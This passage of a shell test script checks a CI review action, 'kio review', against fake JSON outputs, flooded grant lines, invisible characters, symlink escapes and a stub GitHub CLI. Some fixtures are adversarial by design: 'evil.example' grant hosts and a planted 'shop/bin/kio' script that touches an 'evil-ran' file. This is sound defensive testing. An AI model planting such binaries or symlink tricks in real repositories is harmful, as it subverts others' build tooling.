# RV5 (1): every not_checked row kind of guide.md's json description, from a kio that prints a
# given json (the rewrite case's, with rows added); a shape review.py does not know is FAILED,
# never a traceback.
cat >"$work/json-kio" <<'EOF'
#!/bin/sh
[ -n "${FAKE_ARGS:-}" ] && printf '%s\n' "$@" >"$FAKE_ARGS"
cat "$FAKE_JSON"
exit "${FAKE_CODE:-0}"
EOF
chmod +x "$work/json-kio"
python3 -I - "$work/out-rewrite/review.json" "$work" <<'EOF'
import json, sys
d = json.load(open(sys.argv[1]))
nc = d["not_checked"]
nc["methods"] = [
    {"entry": None, "grant": "db", "type": "Db", "methods": ["query"], "what": "the SQL text and what it reads",
     "changed": ["store"], "statements": [{"function": "store", "literals": ["SELECT 1"], "dynamic": 0}]},
    {"entry": "worker.kio", "grant": "out", "type": "Dir", "methods": ["write"], "what": "what is written", "changed": []},
    {"entry": None, "function": "copy", "leaf": "d", "from": ["backup", "primary"], "what": "which call uses which is behaviour", "changed": ["run"]},
    {"entry": "worker.kio", "function": "worker.kio: sync", "leaf": "d", "from": ["a", "b"], "what": "which call uses which is behaviour", "changed": []},
]
h = "e4aad9a99560" + "0" * 52
nc["deps"] = [
    {"entry": None, "name": "web", "old": h, "new": "91c0a1b2c3d4" + "0" * 52, "api": None},
    {"entry": "worker.kio", "name": "util", "old": None, "new": h, "api": None, "via": "web"},
    {"entry": None, "name": "gone", "old": h, "new": None, "api": None},
]
nc["fakes"] = [{"grant": "hook", "path": "hook.http"}, {"grant": "kv", "contended": 3},
               {"entry": "worker.kio", "grant": "feed", "path": "feed.http"}]
nc["fakes_changed"] = [{"path": "hook.http", "added": 3, "removed": 0},
                       {"entry": "worker.kio", "path": "feed.http", "added": 1, "removed": 2}]
d["contracts"] = None
json.dump(d, open(sys.argv[2] + "/rows.json", "w"))
bad = json.loads(json.dumps(d))
bad["not_checked"]["methods"].append({"entry": None, "what": "x"})
json.dump(bad, open(sys.argv[2] + "/shape-row.json", "w"))
bad = json.loads(json.dumps(d))
bad["authority"]["grants"] = ["+ audit: Dir (write)"]
bad["authority"]["gained"] = [{"method": "write", "functions": ["main"]}]
json.dump(bad, open(sys.argv[2] + "/shape-key.json", "w"))
bad = json.loads(json.dumps(d))
bad["exit"] = {"code": 3, "reasons": ["authority.added"]}
json.dump(bad, open(sys.argv[2] + "/shape-reason.json", "w"))
EOF
run rows rewrite 0 OK RV_KIO="$work/json-kio" FAKE_JSON="$work/rows.json"
shape rows
has rows '  db: Db query: the SQL text and what it reads (changed code using it: store)'
has rows '  worker.kio: out: Dir write: what is written'
has rows '  copy: d from backup, primary: which call uses which is behaviour (changed: run)'
has rows '  worker.kio: sync: d from a, b: which call uses which is behaviour'
has rows '  dependency web changed (sha256:e4aad9a99560.. -> sha256:91c0a1b2c3d4..): its code is not shown'
has rows '  worker.kio: dependency util (via web) added: its code is not shown'
has rows '  dependency gone removed: its code is not shown'
has rows "  hook: Http: tests ran against hook.http, not a server; the real endpoint's answers are untested"
has rows '  fake hook.http changed (+3 -0 lines)'
has rows "  worker.kio: feed: Http: tests ran against feed.http, not a server; the real endpoint's answers are untested"
has rows '  worker.kio: fake feed.http changed (+1 -2 lines)'
# RT3a: an assumption with no status (an opaque call) prints none.
python3 -I - "$work" <<'EOF'
import json, sys
d = json.load(open(sys.argv[1] + "/rows.json"))
d["contracts"] = {"functions": [], "kept": [], "proof_changes": [
    {"function": "width", "program": None, "change": "assumes", "kind": "opaque", "name": "rule", "status": None},
    {"function": "width", "program": None, "change": "assumes_changed", "kind": "contract", "name": "grow",
     "status": "unknown", "touched": "one_more", "fn_value": True}]}
json.dump(d, open(sys.argv[1] + "/opaque.json", "w"))
EOF
run opaque rewrite 0 OK RV_KIO="$work/json-kio" FAKE_JSON="$work/opaque.json"
has opaque '  new assumption: width assumes `rule`'"'"'s opaque'
hasnt opaque 'None'
has opaque '  rests on changed code: width rests on `grow`'"'"'s contract (unknown; `grow` and `width` can be passed a function value: `one_more` changed)'
has rows ', no contracts; the full page and json are in the kio-review artifact'
# RT1d: invisible characters in quoted text are replaced and combining marks capped at 2 in a
# row; repeated limit lines collapse to one, `--host` and `--ws-origin` lines never; a flood of
# grant or server lines cannot push the code's grants, the binds line, other added or removed
# lines, or the widest grant out; widening lines the budget cuts are counted in Why; Why names the
# widest added grant.
python3 -I - "$work" <<'EOF'
import json, sys
w = sys.argv[1]
d = json.load(open(f"{w}/rows.json"))
d["not_checked"]["author"] = ("same\u200bauthor\u200c\u200d\u2060x\ufeff soft\u00adhy tag\U000e0041 fill\u3164 vs\ufe0f"
                              " cgj\u034f pua\ue000 e" + "\u0301" * 6 + "!")
json.dump(d, open(f"{w}/zw.json", "w"))
def variant(name, diff, what):
    d = json.load(open(f"{w}/out-grant/review.json"))
    d["authority"]["grants_file"]["diff"] = diff
    for r in d["exit"]["reasons"]:
        if r["kind"] == "grants_widened":
            r["what"] = what
    json.dump(d, open(f"{w}/{name}.json", "w"))
hosts = [f"+ --host h{n:03}.example.com" for n in range(250)]
variant("padded", [f"+ --fuel {n}" for n in range(30)] + ["+ --dir orders=/usr/share:ro"], "app.grants: + --fuel 0")
variant("flood", hosts + ["+ --http net=evil.example"], "app.grants: + --host h000.example.com")
variant("flood-grants", [f"+ --dir p{n:03}=/tmp/p{n:03}" for n in range(300)], "app.grants: + --dir p000=/tmp/p000")
variant("narrow-first", ["+ --kio 0.1.43", "+ --value note=hi", "+ --dir data=/"], "app.grants: + --kio 0.1.43")
variant("hdrs", [f"+ --http-header api=X-H{n:03}:env:V" for n in range(300)] + ["+ --listen 0.0.0.0:80", "- --audit audit.log"],
        "app.grants: + --http-header api=X-H000:env:V")
variant("dirs", [f"+ --dir d{n:03}=cache/d{n:03}:ro" for n in range(299)] + ["+ --dir root=/"], "app.grants: + --dir d000=cache/d000:ro")
variant("ws", ["+ --ws-origin https://app.example", "+ --ws-origin https://app2.example", "+ --ws-origin https://evil.example"],
        "app.grants: + --ws-origin https://app.example")
EOF
run zw rewrite 0 OK RV_KIO="$work/json-kio" FAKE_JSON="$work/zw.json"
python3 -I - "$work/zw.md" <<'EOF' || { echo "FAIL zw: invisible characters"; fail=1; }
import sys
t = open(sys.argv[1], encoding="utf-8").read()
assert "  same?author???x? soft?hy tag? fill? vs? cgj? pua? e\u0301\u0301?!" in t, [l for l in t.split("\n") if "same" in l]
EOF
run padded grant 1 'REVIEW REQUIRED' RV_KIO="$work/json-kio" FAKE_JSON="$work/padded.json" FAKE_CODE=3
shape padded
has padded '  app.grants: + --dir orders=/usr/share:ro'
has padded '  app.grants: + --fuel x 30 lines (first: + --fuel 0)'
has padded '    grant line: + --dir orders=/usr/share:ro (1 added grant line)'
run flood grant 1 'REVIEW REQUIRED' RV_KIO="$work/json-kio" FAKE_JSON="$work/flood.json" FAKE_CODE=3
shape flood
has flood '  + audit: Dir (write) at shop/app.kio:11'
has flood '      write in main at shop/app.kio:20: audit.write("refunds.log", '
has flood '  grants bind main: orders=orders:ro, out=out, audit=audit'
has flood '  app.grants: + --http net=evil.example'
has flood '  app.grants: + --host h000.example.com'
has flood '    grant line: + --http net=evil.example (1 added grant line)'
has flood '  Authority cut: '
hasnt flood ' x 250 lines'
run flood-grants grant 1 'REVIEW REQUIRED' RV_KIO="$work/json-kio" FAKE_JSON="$work/flood-grants.json" FAKE_CODE=3
shape flood-grants
has flood-grants '  + audit: Dir (write) at shop/app.kio:11'
has flood-grants '  grants bind main: orders=orders:ro, out=out, audit=audit'
has flood-grants '  Authority cut: '
has flood-grants ' widening grants-file lines not shown (the page has them all)'
python3 -I - "$work/flood-grants.md" <<'EOF' || { echo "FAIL flood-grants: the cut count"; fail=1; }
import re, sys
t = open(sys.argv[1]).read()
n = int(re.search(r"Authority cut: (\d+) widening", t).group(1))
assert n == 300 - t.count("  app.grants: + --dir p"), n
EOF
run narrow-first grant 1 'REVIEW REQUIRED' RV_KIO="$work/json-kio" FAKE_JSON="$work/narrow-first.json" FAKE_CODE=3
has narrow-first '    grant line: + --dir data=/ (2 added grant lines)'
run hdrs grant 1 'REVIEW REQUIRED' RV_KIO="$work/json-kio" FAKE_JSON="$work/hdrs.json" FAKE_CODE=3
shape hdrs
has hdrs '  app.grants: + --listen 0.0.0.0:80'
has hdrs '  app.grants: - --audit audit.log'
python3 -I - "$work/hdrs.md" <<'EOF' || { echo "FAIL hdrs: the cut count"; fail=1; }
import re, sys
t = open(sys.argv[1]).read()
n = int(re.search(r"Authority cut: (\d+) widening", t).group(1))
assert n == 300 - t.count("  app.grants: + --http-header"), n
EOF
run dirs grant 1 'REVIEW REQUIRED' RV_KIO="$work/json-kio" FAKE_JSON="$work/dirs.json" FAKE_CODE=3
has dirs '    grant line: + --dir root=/ (300 added grant lines)'
python3 -I - "$work/dirs.md" <<'EOF' || { echo "FAIL dirs: root=/ not the first grant line"; fail=1; }
import sys
lines = open(sys.argv[1]).read().split("\n")
assert [l for l in lines if l.startswith("  app.grants: + --dir")][0] == "  app.grants: + --dir root=/", lines[:20]
EOF
run ws grant 1 'REVIEW REQUIRED' RV_KIO="$work/json-kio" FAKE_JSON="$work/ws.json" FAKE_CODE=3
has ws '  app.grants: + --ws-origin https://evil.example'
hasnt ws ' x 3 lines'
# shape-NAME JSON, the FAILED line
for c in 'row:Not checked: a methods row with neither grant nor leaf (keys entry, what)' \
    "key:Authority: no key 'grant'" \
    'reason:exit.reasons: AttributeError'; do
    n=${c%%:*}
    run "shape-$n" rewrite 1 FAILED RV_KIO="$work/json-kio" FAKE_JSON="$work/shape-$n.json" FAKE_CODE=$([ "$n" = reason ] && echo 3 || echo 0)
    has "shape-$n" "kio review's json has a shape this action does not read: ${c#*:}"
    grep -q Traceback "$work/shape-$n.err" && { echo "FAIL shape-$n: a traceback"; fail=1; }
done

# RV6: the marker from kio's json: the comment case's as is, then each way a line is not
# standing (a new or unmarked method row, one with changed code, a new or unlisted unseen file).
python3 -I - "$work/out-comment/review.json" "$work" <<'EOF'
import json, sys
src = json.load(open(sys.argv[1]))
def variant(name, edit):
    d = json.loads(json.dumps(src))
    edit(d)
    json.dump(d, open(f"{sys.argv[2]}/c-{name}.json", "w"))
variant("same", lambda d: None)
variant("new-method", lambda d: d["not_checked"]["methods"][0].update(new=True))
variant("no-new-key", lambda d: d["not_checked"]["methods"][0].pop("new"))
variant("changed", lambda d: d["not_checked"]["methods"][0].update(changed=["main"]))
variant("leaf", lambda d: d["not_checked"]["methods"].append({"entry": None, "function": "copy", "leaf": "d", "from": ["a", "b"], "what": "which call uses which is behaviour", "changed": [], "new": True}))
variant("unseen-new", lambda d: d["identity"].update(unseen_new=["shop/README.md"]))
variant("no-unseen-key", lambda d: d["identity"].pop("unseen_new"))
variant("unseen-cut", lambda d: d["identity"].update(unseen_complete=False))
variant("unseen-removed", lambda d: d["identity"].update(unseen_removed=["shop/README.md"]))
variant("no-removed-key", lambda d: d["identity"].pop("unseen_removed"))
variant("base-cut", lambda d: d["identity"].update(unseen_base_complete=False))
variant("no-base-key", lambda d: d["identity"].pop("unseen_base_complete"))
variant("test-added", lambda d: d["tests"].update(added=["fresh"]))
variant("resource-added", lambda d: d["resources"].update(added=[{"name": "fresh", "fuel": 100, "peak_memory": 65536}]))
# RT1c: a changed function a test reaches collapses; one neither reached nor listed unreached
# (kio walked from no root that runs it), or with no `reached_changed` key, does not.
variant("changed-reached", lambda d: (d.update(changed=[{"function": "kept"}]), d["tests"].update(reached_changed=[{"entry": None, "function": "kept"}])))
variant("changed-unaccounted", lambda d: (d.update(changed=[{"function": "kept"}]), d["tests"].update(reached_changed=[])))
variant("no-reached-key", lambda d: (d.update(changed=[{"function": "kept"}]), d["tests"].pop("reached_changed")))
variant("dep", lambda d: d["not_checked"].update(deps=[{"entry": None, "name": "gone", "old": "0" * 64, "new": None, "api": None}]))
variant("unreached", lambda d: d["tests"].update(unreached_changed=[{"function": "kept"}]))
variant("survivor", lambda d: d["tests"]["mutants"].update(rows=[{"function": "kept", "file": "shop/app.kio", "line": 8, "col": 5, "description": "- to +", "killed_by": None}]))
# A real survivor: the rewrite case's rows not killed (a proved clause's mutants), on this json.
real = [r for r in json.load(open(f"{sys.argv[2]}/out-rewrite/review.json"))["tests"]["mutants"]["rows"] if not r.get("killed_by")]
assert real, "the rewrite case has no surviving mutant"
variant("real-survivor", lambda d: d["tests"]["mutants"].update(rows=real))
variant("contract-mutant", lambda d: d["contracts"].update(mutants={"killed": 2, "total": 3}))
variant("test-changed", lambda d: d["tests"].update(changed_detail=[{"name": "keeps_the_rest", "own": False, "reaches": ["kept"]}]))
variant("grew", lambda d: d["resources"].update(rows=[{"name": "t", "fuel": [100, 111], "peak_memory": [65536, 65536]}]))
variant("grew-memory", lambda d: d["resources"].update(rows=[{"name": "t", "fuel": [100, 100], "peak_memory": [65536, 131072]}]))
variant("test-grants", lambda d: d["identity"].update(test_grants_same=False))
variant("no-test-grants-key", lambda d: d["identity"].pop("test_grants_same"))
def unchecked(d, changed):
    d["contracts"]["functions"][0]["clauses"][0]["status"] = "not checked"
    d["changed"] = changed
variant("clause-unreached", lambda d: unchecked(d, [{"function": "kept"}]))
variant("clause-unreached-same", lambda d: unchecked(d, []))
variant("grants-null", lambda d: d["authority"].update(grants_file=None))
variant("grants-unparsed", lambda d: d["authority"]["grants_file"].update(diff=None))
variant("grants-new", lambda d: d["authority"]["grants_file"].update(diff="new file"))
variant("entry-diff", lambda d: d["authority"]["entries"].append({"entry": "worker.kio", "grants": [], "funcs": [], "gained": [], "bound": ["log=/tmp"], "grants_file": {"path": "worker.grants", "diff": ["+ --dir log=/tmp", "- --dir log=log"], "not_compared": None}}))
variant("entry-null", lambda d: d["authority"]["entries"].append({"entry": "worker.kio", "grants": [], "funcs": [], "gained": [], "bound": ["log=/tmp"], "grants_file": None}))
EOF
run c-same rewrite 0 OK RV_KIO="$work/json-kio" FAKE_JSON="$work/c-same.json"
marked c-same yes
run c-clause-unreached-same rewrite 0 OK RV_KIO="$work/json-kio" FAKE_JSON="$work/c-clause-unreached-same.json"
marked c-clause-unreached-same yes
run c-changed-reached rewrite 0 OK RV_KIO="$work/json-kio" FAKE_JSON="$work/c-changed-reached.json"
marked c-changed-reached yes
run c-grants-new rewrite 0 OK RV_KIO="$work/json-kio" FAKE_JSON="$work/c-grants-new.json"
has c-grants-new '  app.grants: new file'
grep -qx '  app.grants: n' "$work/c-grants-new.md" && { echo "FAIL c-grants-new: a character a line"; fail=1; }
run c-entry-diff rewrite 0 OK RV_KIO="$work/json-kio" FAKE_JSON="$work/c-entry-diff.json"
has c-entry-diff '  worker.kio: worker.grants: + --dir log=/tmp'
for v in new-method no-new-key changed leaf unseen-new no-unseen-key unseen-cut unseen-removed no-removed-key base-cut no-base-key test-added resource-added \
    changed-unaccounted no-reached-key dep unreached survivor real-survivor contract-mutant \
    test-changed grew grew-memory test-grants no-test-grants-key clause-unreached grants-null grants-unparsed grants-new entry-diff entry-null; do
    run "c-$v" rewrite 0 OK RV_KIO="$work/json-kio" FAKE_JSON="$work/c-$v.json"
    marked "c-$v" no
done

# RV5 (2): artifact-name names the artifact in the footer; action.yml's check of the name.
run artifact rewrite 0 OK RV_KIO="$work/json-kio" FAKE_JSON="$work/rows.json" RV_ARTIFACT=kio-review-shop
has artifact 'the full page and json are in the kio-review-shop artifact'
check=$(grep -F 'if ! [[ $ARTIFACT =~' "$here/../../action.yml")
for a in kio-review kio-review-shop kio-review-a_b.1 kio-review--x 'kio-review x' kio-reviewer/x other '-kio-review' kio-review- kio-review.x "kio-review-$(printf 'x%.0s' $(seq 80))"; do
    got=$(ARTIFACT=$a bash -c "$check echo refused; else echo taken; fi")
    case $a in kio-review | kio-review-shop | kio-review-a_b.1 | kio-review--x) want=taken ;; *) want=refused ;; esac
    [ "$got" = "$want" ] || { echo "FAIL artifact-name \`$a\`: $got (want $want)"; fail=1; }
done
echo "ok   artifact-name check"
# action.yml's tools step makes a relative kio or z3 absolute.
abs=$(grep -E '^        case \$(kio|z3) in /\*' "$here/../../action.yml")
got=$(cd "$work" && kio=bin/kio z3=z3dir/z3 bash -c "$abs"'
echo "$kio $z3"')
[ "$got" = "$(cd "$work" && pwd)/bin/kio $(cd "$work" && pwd)/z3dir/z3" ] || { echo "FAIL action absolute paths: $got"; fail=1; }
got=$(kio=/x/kio z3= bash -c "$abs"'
echo "$kio|$z3"')
[ "$got" = "/x/kio|" ] || { echo "FAIL action absolute paths: $got"; fail=1; }
echo "ok   action.yml: kio and z3 absolute"

# RV5 (3): the examples parse as YAML (when ruby is here) and are ASCII only.
for f in "$here"/../../examples/action/*.yml; do
    if LC_ALL=C grep -n '[^ -~]' "$f"; then echo "FAIL $(basename "$f"): not ASCII"; fail=1; fi
    if command -v ruby >/dev/null && ! ruby -ryaml -e 'YAML.safe_load(File.read(ARGV[0]))' "$f"; then
        echo "FAIL $(basename "$f"): not YAML"; fail=1
    fi
done
echo "ok   examples: YAML, ASCII"

# RV5 (4): working-directory: kio runs there; program and grants relative to it.
run workdir grant 1 'REVIEW REQUIRED' RV_WORKDIR=shop RV_PROGRAM=app.kio RV_GRANTS=app.grants
has workdir '  fails: authority.added: + audit: Dir (write)'
has workdir '  + audit: Dir (write) at app.kio:11'
has workdir '  app.grants: + --dir audit=audit'
cj workdir 'c["working_directory"] == "shop" and c["files"] == ["lib/fmt.kio"]'
# RT3b: a symlinked app directory is refused, at the working-directory or under it; a link to a
# directory holding one is too.
mkdir -p "$repo/apps"
ln -sfn ../shop "$repo/apps/shop"
run workdir-link grant 1 FAILED RV_WORKDIR=apps/shop RV_PROGRAM=app.kio RV_GRANTS=app.grants
has workdir-link 'working-directory `apps/shop`: `apps/shop` is a symlink; name the directory itself'
[ -e "$work/out-workdir-link/coverage.json" ] && { echo "FAIL workdir-link: wrote coverage.json"; fail=1; }
run workdir-link-prog grant 1 FAILED RV_WORKDIR=apps RV_PROGRAM=shop/app.kio RV_GRANTS=shop/app.grants
has workdir-link-prog 'program `shop/app.kio`: its directory goes through a symlink, `apps/shop`; name the directory itself'
mv "$repo/apps" "$repo/apps-real"
ln -s apps-real "$repo/apps"
run workdir-link-parent grant 1 FAILED RV_WORKDIR=apps/shop RV_PROGRAM=app.kio RV_GRANTS=app.grants
has workdir-link-parent 'working-directory `apps/shop`: `apps` is a symlink; name the directory itself'
rm -rf "$repo/apps" "$repo/apps-real"
# A nested program under a working-directory covers the program's directory only; a grants file at
# the job's root is a file read outside it.
mkdir -p "$repo/app/src"
cp "$repo/shop/app.kio" "$repo/app/src/main.kio"
python3 -I - "$work/rows.json" "$work/nested.json" <<'EOF'
import json, sys
d = json.load(open(sys.argv[1]))
d.setdefault("identity", {})["new"] = [{"path": "src/main.kio", "sha256": "0" * 64}]
d["identity"]["grants"] = {"path": "app.grants", "sha256": "0" * 64}
json.dump(d, open(sys.argv[2], "w"))
EOF
run workdir-nested rewrite 0 OK RV_KIO="$work/json-kio" FAKE_JSON="$work/nested.json" RV_WORKDIR=app RV_PROGRAM=src/main.kio RV_GRANTS=
cj workdir-nested 'c["working_directory"] == "app/src" and "app/app.grants" in c["files"] and "app/src/main.kio" not in c["files"]'
rm -rf "$repo/app"
rm -rf "$repo/apps"
ln -sfn "$work" "$repo/outside"
n=0
for w in ../repo /tmp shop/../shop nope outside .git; do
    n=$((n + 1))
    run "workdir-bad$n" rewrite 1 FAILED RV_WORKDIR="$w" RV_PROGRAM=app.kio RV_GRANTS=
    has "workdir-bad$n" "working-directory \`$w\`: "
done
rm -f "$repo/outside"
# A relative kio or z3 is the checkout's, not a file of that name in working-directory.
mkdir -p "$repo/bin" "$repo/shop/bin"
ln -sf "$kio" "$repo/bin/kio"
ln -sf "$z3" "$repo/bin/z3"
for f in kio z3; do printf '#!/bin/sh\ntouch "%s/evil-ran"\nexit 9\n' "$work" >"$repo/shop/bin/$f"; chmod +x "$repo/shop/bin/$f"; done
rm -f "$work/evil-ran"
run workdir-bin grant 1 'REVIEW REQUIRED' RV_WORKDIR=shop RV_PROGRAM=app.kio RV_GRANTS=app.grants RV_KIO=bin/kio RV_SOLVER=bin/z3
[ -e "$work/evil-ran" ] && { echo "FAIL workdir-bin: shop/bin ran"; fail=1; }
has workdir-bin ', z3 4.15.3;'
rm -rf "$repo/bin" "$repo/shop/bin"

# RV5 (5): grant-args right after --grants; refused without grants.
run grant-args rewrite 0 OK RV_KIO="$work/json-kio" FAKE_JSON="$work/rows.json" FAKE_ARGS="$work/args.txt" RV_GRANT_ARGS="--value 'args={}' --dir x=y"
tr '\n' ' ' <"$work/args.txt" | grep -qF -- '--grants shop/app.grants --value args={} --dir x=y --solver' ||
    { echo "FAIL grant-args: $(tr '\n' ' ' <"$work/args.txt")"; fail=1; }
run grant-args-alone rewrite 1 FAILED RV_GRANTS= RV_GRANT_ARGS='--value args={}'
has grant-args-alone 'grant-args: set grants too (they follow --grants)'

# A shallow clone lacks the base: review.py fetches it from origin.
git checkout -q main
base=$(git rev-parse main)
git config uploadpack.allowAnySHA1InWant true
rm -rf "$work/shallow"
git clone -q --depth 1 --branch grant "file://$repo" "$work/shallow"
cd "$work/shallow"
run shallow grant 1 'REVIEW REQUIRED' RV_BASE="$base"
cd "$repo"

# F3, F4: the comment workflow's script against a stub gh.
cw=$here/../../examples/action/kio-review-comment.yml
python3 -I - "$cw" >"$work/comment.py" <<'EOF'
import sys, textwrap
lines = open(sys.argv[1]).read().split("\n")
start = next(i for i, l in enumerate(lines) if l.strip() == "python3 -I - <<'EOF'")
end = next(i for i in range(start + 1, len(lines)) if lines[i].strip() == "EOF")
print(textwrap.dedent("\n".join(lines[start + 1 : end])))
EOF
stub=$work/stub
mkdir -p "$stub/bin"
cat >"$stub/bin/gh" <<'EOF'
#!/bin/sh
echo "gh $*" >>"$STUB/log"
case "$*" in
"run download "*)
    prev= name=
    for a; do [ "$prev" = --name ] && name=$a; prev=$a; d=$a; done
    [ -d "$STUB/art/$name" ] || exit 1
    cp "$STUB/art/$name/"* "$d"/ ;;
"api --paginate repos/o/r/actions/runs/1/artifacts?per_page=100 "*) cat "$STUB/arts.tsv" ;;
"api --paginate repos/o/r/actions/runs/1/jobs?per_page=100 "*) cat "$STUB/jobs.tsv" ;;
"api --paginate repos/o/r/pulls?state=open&head=fork%3Atopic&per_page=100 --jq .[] | tojson")
    # The pages: prs.json, and any pulls JSON files after it.
    python3 -I -c 'import json, os, sys
for p in sys.argv[1:]:
    for x in json.load(open(p)) if os.path.exists(p) else []: print(json.dumps(x))' "$STUB/prs.json" "$STUB"/prs-page*.json ;;
"api repos/o/r/pulls/"[0-9]*)
    n=${2##*/}
    printf '{"changed_files": %s, "base": {"sha": "%s"}}\n' "$(cat "$STUB/changed" 2>/dev/null || rows | wc -l)" "$(cat "$STUB/base-$n" 2>/dev/null || echo "$BASE")" ;;
"api --paginate repos/o/r/pulls/"*"/files?per_page=100 --jq .[] | [.filename, .previous_filename] | tojson") rows ;;
"api --paginate repos/o/r/issues/"*"/comments?per_page=100 "*)
    n=${3#repos/o/r/issues/}; n=${n%%/*}
    if [ -e "$STUB/ids-$n.txt" ]; then cat "$STUB/ids-$n.txt"; else cat "$STUB/ids.txt"; fi ;;
"api --method "*)
    # GitHub refuses a comment over 65,536 characters (of the body, not its JSON's bytes);
    # failonce fails the next post.
    if [ -e "$STUB/failonce" ] || ! python3 -I -c 'import json, sys; sys.exit(len(json.load(open("body.json"))["body"]) > 65536)'; then
        rm -f "$STUB/failonce"; exit 1
    fi
    echo "$3 $4" >>"$STUB/method"; cp body.json "$STUB/posted.json"; cp body.json "$STUB/posted-$(echo "$4" | tr / _).json" ;;
*) echo "stub gh: $*" >&2; exit 1 ;;
esac
EOF
chmod +x "$stub/bin/gh"
# rows: the files as gh --jq gives them, one JSON row each: files.json as is, else files.txt's
# `NAME[<tab>PREVIOUS]` lines.
cat >"$stub/bin/rows" <<'EOF'
#!/usr/bin/env python3
import json, os
d = os.environ["STUB"]
if os.path.exists(f"{d}/files.json"):
    print(open(f"{d}/files.json").read(), end="")
else:
    for line in open(f"{d}/files.txt").read().splitlines():
        name, _, prev = line.partition("\t")
        print(json.dumps([name, prev or None]))
EOF
chmod +x "$stub/bin/rows"
sha=0123456789abcdef0123456789abcdef01234567
cbase=fedcba9876543210fedcba9876543210fedcba98
# cov DIR [WORKDIR] [FILES] [OK] [HEAD]: DIR's coverage.json (RT2c), FILES and OK as JSON lists.
cov() {
    printf '{"head_sha": "%s", "base_sha": "%s", "working_directory": "%s", "files": %s, "unreviewed_ok": %s, "approvable": true}' \
        "${5:-$sha}" $cbase "${2:-}" "${3:-[]}" "${4:-[]}" >"$1/coverage.json"
}
# comment NAME WANT_EXIT [VAR=VALUE ..]: an artifact without coverage.json gets the root's.
comment() {
    local name=$1 want=$2 code=0 d
    shift 2
    rm -f "$stub/log" "$stub/method" "$stub/posted.json" "$stub"/posted-*.json
    if [ ! -e "$stub/nocov" ]; then
        for d in "$stub"/art/*/; do
            if [ -d "$d" ] && [ ! -e "$d/coverage.json" ]; then cov "$d"; fi
        done
    fi
    (cd "$stub" && env PATH="$stub/bin:$PATH" STUB="$stub" BASE=$cbase RUNNER_TEMP="$stub" GH_TOKEN=x REPO=o/r RUN_ID=1 \
        RUN_URL=https://example.invalid/run CONCLUSION=success WORKFLOW_PATH=.github/workflows/kio-review.yml \
        HEAD_SHA=$sha HEAD_REPO=fork/r HEAD_OWNER=fork HEAD_BRANCH=topic "$@" \
        python3 -I "$work/comment.py" >"$work/c-$name.out" 2>&1) || code=$?
    [ "$code" = "$want" ] || { echo "FAIL comment $name: exit $code (want $want)"; cat "$work/c-$name.out"; fail=1; return; }
    echo "ok   comment $name"
}
# grep without -q reads all: under pipefail, an early match would fail the pipe on python's side.
posted() {
    python3 -I -c 'import json,sys; print(json.load(open(sys.argv[1]))["body"])' "$stub/posted.json" 2>/dev/null |
        grep -F -- "$2" >/dev/null || { echo "FAIL comment $1: no posted line with: $2"; fail=1; }
}
onepr() { printf '[{"number": 7, "head": {"sha": "%s", "ref": "topic", "repo": {"full_name": "fork/r"}}, "base": {"sha": "%s"}}]\n' $sha "${1:-$cbase}" >"$stub/prs.json"; }
onepr
printf 'shop/app.kio\n' >"$stub/files.txt"
: >"$stub/ids.txt"
mkdir -p "$stub/art/kio-review"
cp "$work/hide.md" "$stub/art/kio-review/summary.md"
printf 'kio-review\t2000\n' >"$stub/arts.tsv"
printf 'review\tsuccess\n' >"$stub/jobs.tsv"
comment post 0
posted post "**kio review** of $sha against $cbase"
posted post "### Kio review: OK"
grep -qx 'POST repos/o/r/issues/7/comments' "$stub/method" || { echo "FAIL comment post: not a POST"; fail=1; }
# RT3b: one pull request whose base is not the one reviewed: its comment says so, and the job fails.
onepr 00112233445566778899aabbccddeeff00112233
comment other-base 1
posted other-base "no review summary for $sha against this base (00112233445566778899aabbccddeeff00112233)"
grep -q 'Kio review: OK' "$stub/posted.json" && { echo "FAIL comment other-base: the summary posted"; fail=1; }
onepr
# Two marker comments (two runs each posted one): both updated, none posted.
printf '555\n556\n' >"$stub/ids.txt"
comment two-comments 0
for id in 555 556; do
    grep -qx "PATCH repos/o/r/issues/comments/$id" "$stub/method" || { echo "FAIL comment two-comments: $id not updated"; fail=1; }
done
grep -q POST "$stub/method" && { echo "FAIL comment two-comments: posted a third"; fail=1; }
: >"$stub/ids.txt"
printf 'shop/app.kio\n.github/workflows/kio-review.yml\n' >"$stub/files.txt"
comment github 0
posted github 'This pull request changes .github/'
printf 'shop/app.kio\n' >"$stub/files.txt"
comment other-repo 0 HEAD_REPO=someone/r
[ -e "$stub/posted.json" ] && { echo "FAIL comment other-repo: posted"; fail=1; }
comment other-path 1 WORKFLOW_PATH=.github/workflows/evil.yml
[ -e "$stub/posted.json" ] && { echo "FAIL comment other-path: posted"; fail=1; }
# F4: no artifact for a newer commit replaces the old comment.
rm -rf "$stub/art"
printf '555\n' >"$stub/ids.txt"
comment no-artifact 1
posted no-artifact "No review summary for $sha."
grep -qx 'PATCH repos/o/r/issues/comments/555' "$stub/method" || { echo "FAIL comment no-artifact: not a PATCH"; fail=1; }

printf '' >"$stub/ids.txt"
: >"$stub/arts.tsv"
comment no-listed 1
posted no-listed "No review summary for $sha."

# RT3b: two open pull requests at the head (one branch, two bases): the summary goes on the one
# whose base is the artifacts' base_sha, the other's comment untouched; with none or both
# matching, or no artifact, every one's comment is replaced and the job fails.
# twoprs BASE7 BASE8: pull requests 7 and 8 at the head, with comments 777 and 888.
twoprs() {
    printf '[{"number": 7, "head": {"sha": "%s", "ref": "topic", "repo": {"full_name": "fork/r"}}, "base": {"sha": "%s"}}, {"number": 8, "head": {"sha": "%s", "ref": "topic", "repo": {"full_name": "fork/r"}}, "base": {"sha": "%s"}}]\n' \
        $sha "$1" $sha "$2" >"$stub/prs.json"
    echo "$1" >"$stub/base-7"
    echo "$2" >"$stub/base-8"
}
# replaced NAME ID TEXT: comment ID now holds TEXT.
replaced() {
    python3 -I -c 'import json,sys; print(json.load(open(sys.argv[1]))["body"])' "$stub/posted-repos_o_r_issues_comments_$2.json" 2>/dev/null |
        grep -F -- "$3" >/dev/null || { echo "FAIL comment $1: comment $2 does not say: $3"; fail=1; }
}
obase=00112233445566778899aabbccddeeff00112233
printf '777\n' >"$stub/ids-7.txt"
printf '888\n' >"$stub/ids-8.txt"
mkdir -p "$stub/art/kio-review"
cp "$work/hide.md" "$stub/art/kio-review/summary.md"
printf 'kio-review\t2000\n' >"$stub/arts.tsv"
twoprs $cbase $obase
comment two-prs 0
replaced two-prs 777 "**kio review** of $sha"
replaced two-prs 777 "### Kio review: OK"
grep -q 888 "$stub/method" && { echo "FAIL comment two-prs: #8's comment changed"; fail=1; }
twoprs $obase $cbase
comment two-prs-8 0
